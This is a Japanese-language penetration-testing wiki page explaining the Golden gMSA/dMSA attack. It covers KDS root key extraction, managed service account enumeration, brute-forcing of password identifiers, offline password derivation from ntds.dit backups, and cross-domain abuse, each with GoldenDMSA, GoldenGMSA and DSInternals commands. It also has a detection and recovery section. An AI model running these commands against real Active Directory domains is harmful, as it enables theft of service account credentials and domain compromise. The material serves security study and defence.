# <span class="translation-source-anchor" id="golden-gmsadmsa-attack-offline-derivation-of-managed-service-account-passwords"></span>Golden gMSA/dMSA攻撃（管理サービスアカウントのパスワードをオフラインで導出）

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

Windowsの管理サービスアカウントは、管理者が長期間有効なパスワードを管理することなくサービスを実行するためのドメインプリンシパルです。

1. **gMSA**（グループ管理サービスアカウント）は、`msDS-GroupMSAMembership` / `PrincipalsAllowedToRetrieveManagedPassword`によって許可されたコンピューターが使用できます。
2. **dMSA**（委任管理サービスアカウント）は、**Windows Server 2025**で導入されました。通常の認証を許可されたマシンIDに結び付け、移行ワークフローを通じて従来のサービスアカウントを置き換えることができます。

**Golden dMSA**を**BadSuccessor**と混同しないでください。Golden dMSAはKDSルートキーのマテリアルを侵害して管理アカウントのキーを導出する攻撃です。一方、[BadSuccessor](badsuccessor-dmsa-migration-abuse.md)はdMSAオブジェクトとその移行属性への制御を悪用します。

DCは、各gMSAについて個別に生成した平文パスワードを保存するわけではありません。アカウントのパスワードは、**KDSルートキー**、時間に基づくGroup Key Distribution Protocol（GKDI）キー、およびアカウントSIDから導出されます。ルートキーオブジェクトは、`CN=Master Root Keys,CN=Group Key Distribution Service,CN=Services,CN=Configuration,...`配下の`msKds-ProvRootKey`オブジェクトです。機密値は`msKds-RootKeyData`です。`msDS-ManagedPasswordId`は**GUIDではありません**。KDSルートキーGUID、GKDIの`L0`/`L1`/`L2`インデックス、ドメインおよびフォレストのメタデータを含むバイナリのキー識別子です。DCは、ラベル`GMSA PASSWORD`とコンテキストとしてバイナリSIDを使用してKDFを適用し、gMSAパスワードの取得を許可されたプリンシパルにのみ`MSDS-MANAGEDPASSWORD_BLOB`を公開します。<sup>[[2]](#references)</sup>

通常、dMSAの運用方法は異なります。シークレットはDC上に保持され、KDCが許可されたマシンに認証情報を発行することを想定しています。ただし、dMSAも基盤となるKDS/GKDIのパスワード導出方式を再利用しています。Golden dMSAはそのシークレットを直接再構成するため、想定されたマシンに結び付けられたフローと、サービスホスト上のCredential Guardを回避します。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="golden-gmsa--golden-dmsa-attack"></span>Golden gMSA / Golden dMSA攻撃

KDSルートキーを抽出した攻撃者は、`msDS-ManagedPassword`を読み取らずに、そのキーに関連付けられたアカウントのパスワードを導出できます。これにより、アカウントごとのパスワード取得ACLを回避でき、侵害されたルートキーが引き続き使用されている限り、通常の管理パスワードのローテーション後も有効です。gMSAでは、通常、読み取り可能な`msDS-ManagedPasswordId`から正確なキー識別子を取得できます。ACLで制限されたdMSAの場合、Golden dMSAでは不足している識別子を**1,024個の候補**に絞り込めます。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="prerequisites"></span>前提条件

* 該当するKDSルートキーオブジェクト。通常は、Enterprise Admin / フォレストルートのDomain Admin権限、書き込み可能なDC上の`SYSTEM`権限、または公開された書き込み可能なDCのデータベースやバックアップから取得します。<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>
* 対象アカウントのSID、DNSドメイン、フォレスト名、および`sAMAccountName`。<sup>[[1]](#references)[[2]](#references)</sup>
* gMSAを直接計算する場合は、その`msDS-ManagedPasswordId`のBase64エンコード値。Golden dMSAの場合は、代わりに推測できます。<sup>[[1]](#references)[[2]](#references)</sup>
* [`GoldenDMSA`](https://github.com/Semperis/GoldenDMSA)を実行するための、.NET Framework 4.7.2を備えたx64 Windowsホスト。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="phase-1---extract-the-kds-root-key"></span>フェーズ 1 - KDS ルートキーを抽出する

`GoldenDMSA` と [`GoldenGMSA`](https://github.com/Semperis/GoldenGMSA) は、ルートキーオブジェクトのフィールドを base64 blob としてエクスポートします。ドメイン引数を指定しない場合、ツールはフォレストのルートを照会し、適切な特権を持つディレクトリアクセスを必要とします。<sup>[[1]](#references)[[2]](#references)</sup> ドメイン／フォレスト引数を指定すると、書き込み可能な DC 上の `SYSTEM` は、その DC のローカルな Configuration 名前付けコンテキストのレプリカを照会できます。<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

```cmd
:: GoldenDMSA: Enterprise Admin, or SYSTEM on a writable DC with --domain
GoldendMSA.exe kds
GoldendMSA.exe kds -g KDS_ROOT_KEY_GUID
GoldendMSA.exe kds --domain child.example.local

:: GoldenGMSA equivalents
GoldenGMSA.exe kdsinfo
GoldenGMSA.exe kdsinfo --guid KDS_ROOT_KEY_GUID
```

ルートキーの GUID と base64 形式のルートキーブロブの両方を記録します。レジストリの `SECURITY`/`SYSTEM` ハイブのエクスポートだけでは、KDS ルートキーにはなりません。権威あるデータは AD Configuration パーティションにあります。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="phase-2---enumerate-gmsa--dmsa-objects"></span>フェーズ 2 - gMSA / dMSA オブジェクトを列挙する

gMSA については、`sAMAccountName`、`objectSid`、およびバイナリ形式の `msDS-ManagedPasswordId` を取得します。呼び出し元に `msDS-ManagedPassword` の取得権限がない場合でも、通常は後者を読み取れます。<sup>[[2]](#references)</sup>

```powershell
Get-ADServiceAccount -Filter * -Properties objectSid,msDS-ManagedPasswordId |
    Select-Object sAMAccountName,objectSid,msDS-ManagedPasswordId

GoldenGMSA.exe gmsainfo --domain example.local
```

dMSA の既定 ACL によって、低い権限での LDAP 列挙が妨げられることがあります。`GoldenDMSA info` は、LDAP を照会する方法と、候補 RID を列挙して `\PIPE\lsarpc` 経由で `LsaLookupSids` を使って SID を解決する方法のいずれかを実行し、その後 dMSA をコンピューターアカウントや gMSA と区別できます。<sup>[[1]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe info -d example.local -m ldap
GoldendMSA.exe info -d example.local -m brute -u alice -p PASSWORD -o EXAMPLE -r 5000
```

### <span class="translation-source-anchor" id="phase-3---reconstruct-or-guess-msds-managedpasswordid"></span>フェーズ 3 - `msDS-ManagedPasswordId` を再構成または推測する

キー識別子には `L0Index`、`L1Index`、`L2Index` が含まれ、アカウント作成時刻の後にランダムなビットが続く形式ではありません。Semperis は、パスワード生成処理では候補の `L0Index` が使用されず、`L1Index` と `L2Index` はそれぞれ `0..31` の値に制限されることを発見しました。そのため、ルートキーの GUID、ドメイン、フォレスト、SID が分かっている攻撃者は、`32 * 32 = 1,024` 個すべての候補識別子を構築できます。<sup>[[1]](#references)</sup>

```cmd
:: Write 1,024 base64 ManagedPasswordId candidates to KDS_ROOT_KEY_GUID.txt
GoldendMSA.exe wordlist -s DMSA_SID -d example.local -f example.local -k KDS_ROOT_KEY_GUID

:: Derive and validate candidates; -t caches the successful TGT
GoldendMSA.exe bruteforce -s DMSA_SID -i KDS_ROOT_KEY_GUID -k KDS_ROOT_KEY_BASE64 -d example.local -u svc_dmsa$ -t
```

導出処理はオフラインで行えますが、有効な候補を特定するには通常、認証を試みる必要があります。有効なキーが見つかるまで、Kerberos の事前認証または NTLM 検証の失敗が連続して発生する可能性があります。AES Kerberos キーの場合、ツールが使用する管理アカウントのソルトは、`UPPERCASE.DNS.DOMAIN` + `host` + 末尾の `$` を除いた小文字のアカウント UPN です（例: `EXAMPLE.LOCALhostsvc_dmsa.example.local`）。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="phase-4---compute-and-use-the-password"></span>フェーズ 4 - パスワードを計算して使用する

正確な識別子が分かっている場合、256 バイトのパスワードバッファーを計算し、NTLM/AES のデータに変換します。これらのツールが出力する base64 値は、エンコードされたパスワードバッファーであり、LDAP の `MSDS-MANAGEDPASSWORD_BLOB` そのものでは**ありません**。<sup>[[2]](#references)[[3]](#references)</sup>

```cmd
GoldendMSA.exe compute -s ACCOUNT_SID -k KDS_ROOT_KEY_BASE64 -d example.local -m MANAGED_PASSWORD_ID_BASE64
GoldendMSA.exe convert -d example.local -u svc_account$ -p BASE64_PASSWORD

GoldenGMSA.exe compute --sid ACCOUNT_SID --kdskey KDS_ROOT_KEY_BASE64 --pwdid MANAGED_PASSWORD_ID_BASE64
```

NTLM が受け入れられる環境では NTLM の結果を使用できます。また、管理アカウントが AES のみを使用する場合は、オーバーパス・ザ・ハッシュや TGT の要求に AES キーを使用できます。これにより、攻撃者のマシンを `PrincipalsAllowedToRetrieveManagedPassword` に追加することなく、侵害された管理サービスアカウントの権限、SPN、委任の設定、およびリソースへのアクセス権を得られます。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="offline-derivation-from-a-dc-database-backup"></span>DC データベースのバックアップからオフラインで導出する

データベースの取得については、[Windows 資格情報の窃取](../stealing-credentials/)を参照してください。

**書き込み可能な** DC から取得した `ntds.dit` のコピーがすでにある場合、DSInternals の `Get-ADDBServiceAccount` はそのコピーから gMSA/dMSA オブジェクトと KDS ルートキーを読み取り、管理アカウントの NT ハッシュと Kerberos キーを導出します LDAP クエリやオンラインでの dMSA 候補検証ループは必要ありません。<sup>[[6]](#references)[[7]](#references)</sup> 入力データはデータベース内で暗号化されていないため、`SYSTEM` ハイブや BootKey も不要です。<sup>[[7]](#references)</sup>

```powershell
Import-Module DSInternals
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit'
Get-ADDBServiceAccount -DatabasePath 'C:\ADBackup\ntds.dit' -EffectiveTime (Get-Date).AddMonths(1)
```

`-EffectiveTime` は導出するキーサイクルを選択します。そのため、古いバックアップであっても、引き続き使用されているアカウントと KDS ルートキーが含まれていれば、現在または将来のキーを取得できる**場合があります**。<sup>[[6]](#references)[[7]](#references)</sup> RODC のバックアップを経由する方法ではありません。`msKds-RootKeyData` は RODC のフィルター属性セットに含まれており、このコマンドレットは RODC データベースをサポートしていません。<sup>[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-configuration-partition-abuse"></span>ドメイン間の構成パーティション悪用

KDSルートキーオブジェクトは、フォレストの構成名前付けコンテキストに格納されています。<sup>[[5]](#references)</sup> キーのマテリアルは子ドメインの書き込み可能なDCに複製されますが、`msKds-RootKeyData`はRODCからフィルターされます。<sup>[[5]](#references)[[6]](#references)</sup> その結果、書き込み可能な子ドメインDC上の`SYSTEM`は、ローカルレプリカからフォレストルートのKDSマテリアルを読み取ることができます。子ドメインのドメイン管理者はフォレストルートDCからオブジェクトを直接読み取れないにもかかわらず、ということです。<sup>[[5]](#references)</sup> 攻撃者が親ドメインのgMSAの`msDS-ManagedPasswordId`も読み取れる場合、GoldenGMSAはその親アカウントのパスワードを計算できます。SIDフィルタリングでは、この暗号学的攻撃を防げません。<sup>[[5]](#references)</sup>

```cmd
:: Run as SYSTEM on a writable child.example.local DC
GoldenGMSA.exe kdsinfo --forest child.example.local

:: Query target metadata in the parent, then combine both inputs
GoldenGMSA.exe gmsainfo --domain example.local
GoldenGMSA.exe compute --sid PARENT_GMSA_SID --domain example.local --forest child.example.local
```

## <span class="translation-source-anchor" id="detection-containment-and-recovery"></span>検出、封じ込め、復旧

* `msKds-ProvRootKey`オブジェクトに継承されるように、**Master Root Keys**コンテナーにSACLを構成し、`msKds-RootKeyData`の読み取り成功を監査します。Directory Service Access監査が有効な場合、オンラインでの抽出によりセキュリティイベント**4662**が生成されます。想定されるDCまたはTier-0オペレーター以外の主体を調査してください。これらのSACLとルートキーオブジェクトのACLへの変更も監査してください。<sup>[[1]](#references)[[2]](#references)[[4]](#references)</sup>
* 子ドメインから親ドメインへの攻撃では、侵害された子ドメインDCのローカルレプリカからKDSオブジェクトを読み取るため、フォレストルートドメインではその読み取りが検出されない場合があります。親ドメインでは、`msDS-GroupManagedServiceAccount`オブジェクトの`msDS-ManagedPasswordId`（スキーマGUID `0e78295a-c6d3-0a40-b491-d62251ffa0a6`）の読み取り成功を監査し、別ドメインのプリンシパルによる読み取りを調査してください。<sup>[[5]](#references)</sup>
* KDSオブジェクトへのアクセスと、管理アカウントによる不審なログオン、および末尾に`$`が付くサービスアカウントに対するKerberos/NTLM認証失敗の急増を関連付けてください。事前にデータベースやバックアップが窃取された後のオフライン計算は、稼働中のDCからは確認できません。<sup>[[1]](#references)[[3]](#references)</sup>
* ルートキーが漏えいした後は、通常のパスワードローテーションでは不十分です。Microsoftの最新の復旧手順では、新しいKDSルートキーを作成し、関連するすべてのDCでKDSを再起動してから、影響を受けたアカウントをそのキーに移行します。漏えいの範囲や時期が不明で、安全なローテーションを待てない場合は、侵害されたキーを使用していたすべてのgMSAを置き換えてください。範囲が判明している場合は、安全なローテーションを強制する権威ある復元の手順がMicrosoftから公開されています。古いキーを削除する前に、`msDS-ManagedPasswordId`の新しいキーGUIDを検証してください。<sup>[[4]](#references)</sup>
* DCデータベースとバックアップへのアクセス、構成パーティションのレプリケーション、KDSルートキーの管理はTier-0として扱ってください。`ManagedPasswordIntervalInDays`を短縮すると一部の復旧猶予期間は短くなりますが、すでに侵害されたルートキーを無効化することはできません。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="tooling"></span>ツール

* [`DSInternals`](https://github.com/MichaelGrafnetter/DSInternals) - 書き込み可能なDCのデータベースバックアップから、管理アカウントのキーをオフラインで導出します。<sup>[[7]](#references)</sup>
* [`Semperis/GoldenDMSA`](https://github.com/Semperis/GoldenDMSA) - dMSA/gMSAの列挙、識別子の生成、1,024候補の検証、パスワードの計算、NTLM/AES形式への変換を行います。<sup>[[3]](#references)</sup>
* [`Semperis/GoldenGMSA`](https://github.com/Semperis/GoldenGMSA/) - gMSA/KDSの列挙と、オンライン、オフライン、ドメイン間でのパスワード計算を行います。<sup>[[2]](#references)</sup>
* [`Rubeus`](https://github.com/GhostPack/Rubeus)と[`Impacket`](https://github.com/fortra/impacket) - 許可されたテストで、導出したNTLM/AESキーを使用または検証します。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Golden dMSA - 委任されたマネージドサービスアカウントの認証バイパス](https://www.semperis.com/blog/golden-dmsa-what-is-dmsa-authentication-bypass/)
- [2] [gMSA Active Directory攻撃](https://www.semperis.com/blog/golden-gmsa-attack/)
- [3] [Semperis/GoldenDMSA GitHubリポジトリ](https://github.com/Semperis/GoldenDMSA)
- [4] [Microsoft - Golden gMSA攻撃からの復旧方法](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/recover-from-golden-gmsa-attack)
- [5] [SIDフィルターはドメイン間のセキュリティ境界となるか？ パート5 - Golden gMSA信頼関係攻撃](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [6] [SpecterOps - ntds.ditファイルを最後の一滴まで絞り取る](https://specterops.io/blog/2025/08/14/juicing-ntds-dit-files-last-drop-dsinternals-powershell-active-directory-offline-attacks/)
- [7] [DSInternals - Get-ADDBServiceAccountのドキュメント](https://github.com/MichaelGrafnetter/DSInternals/blob/master/Documentation/PowerShell/Get-ADDBServiceAccount.md)
{{#include ../../banners/hacktricks-training.md}}
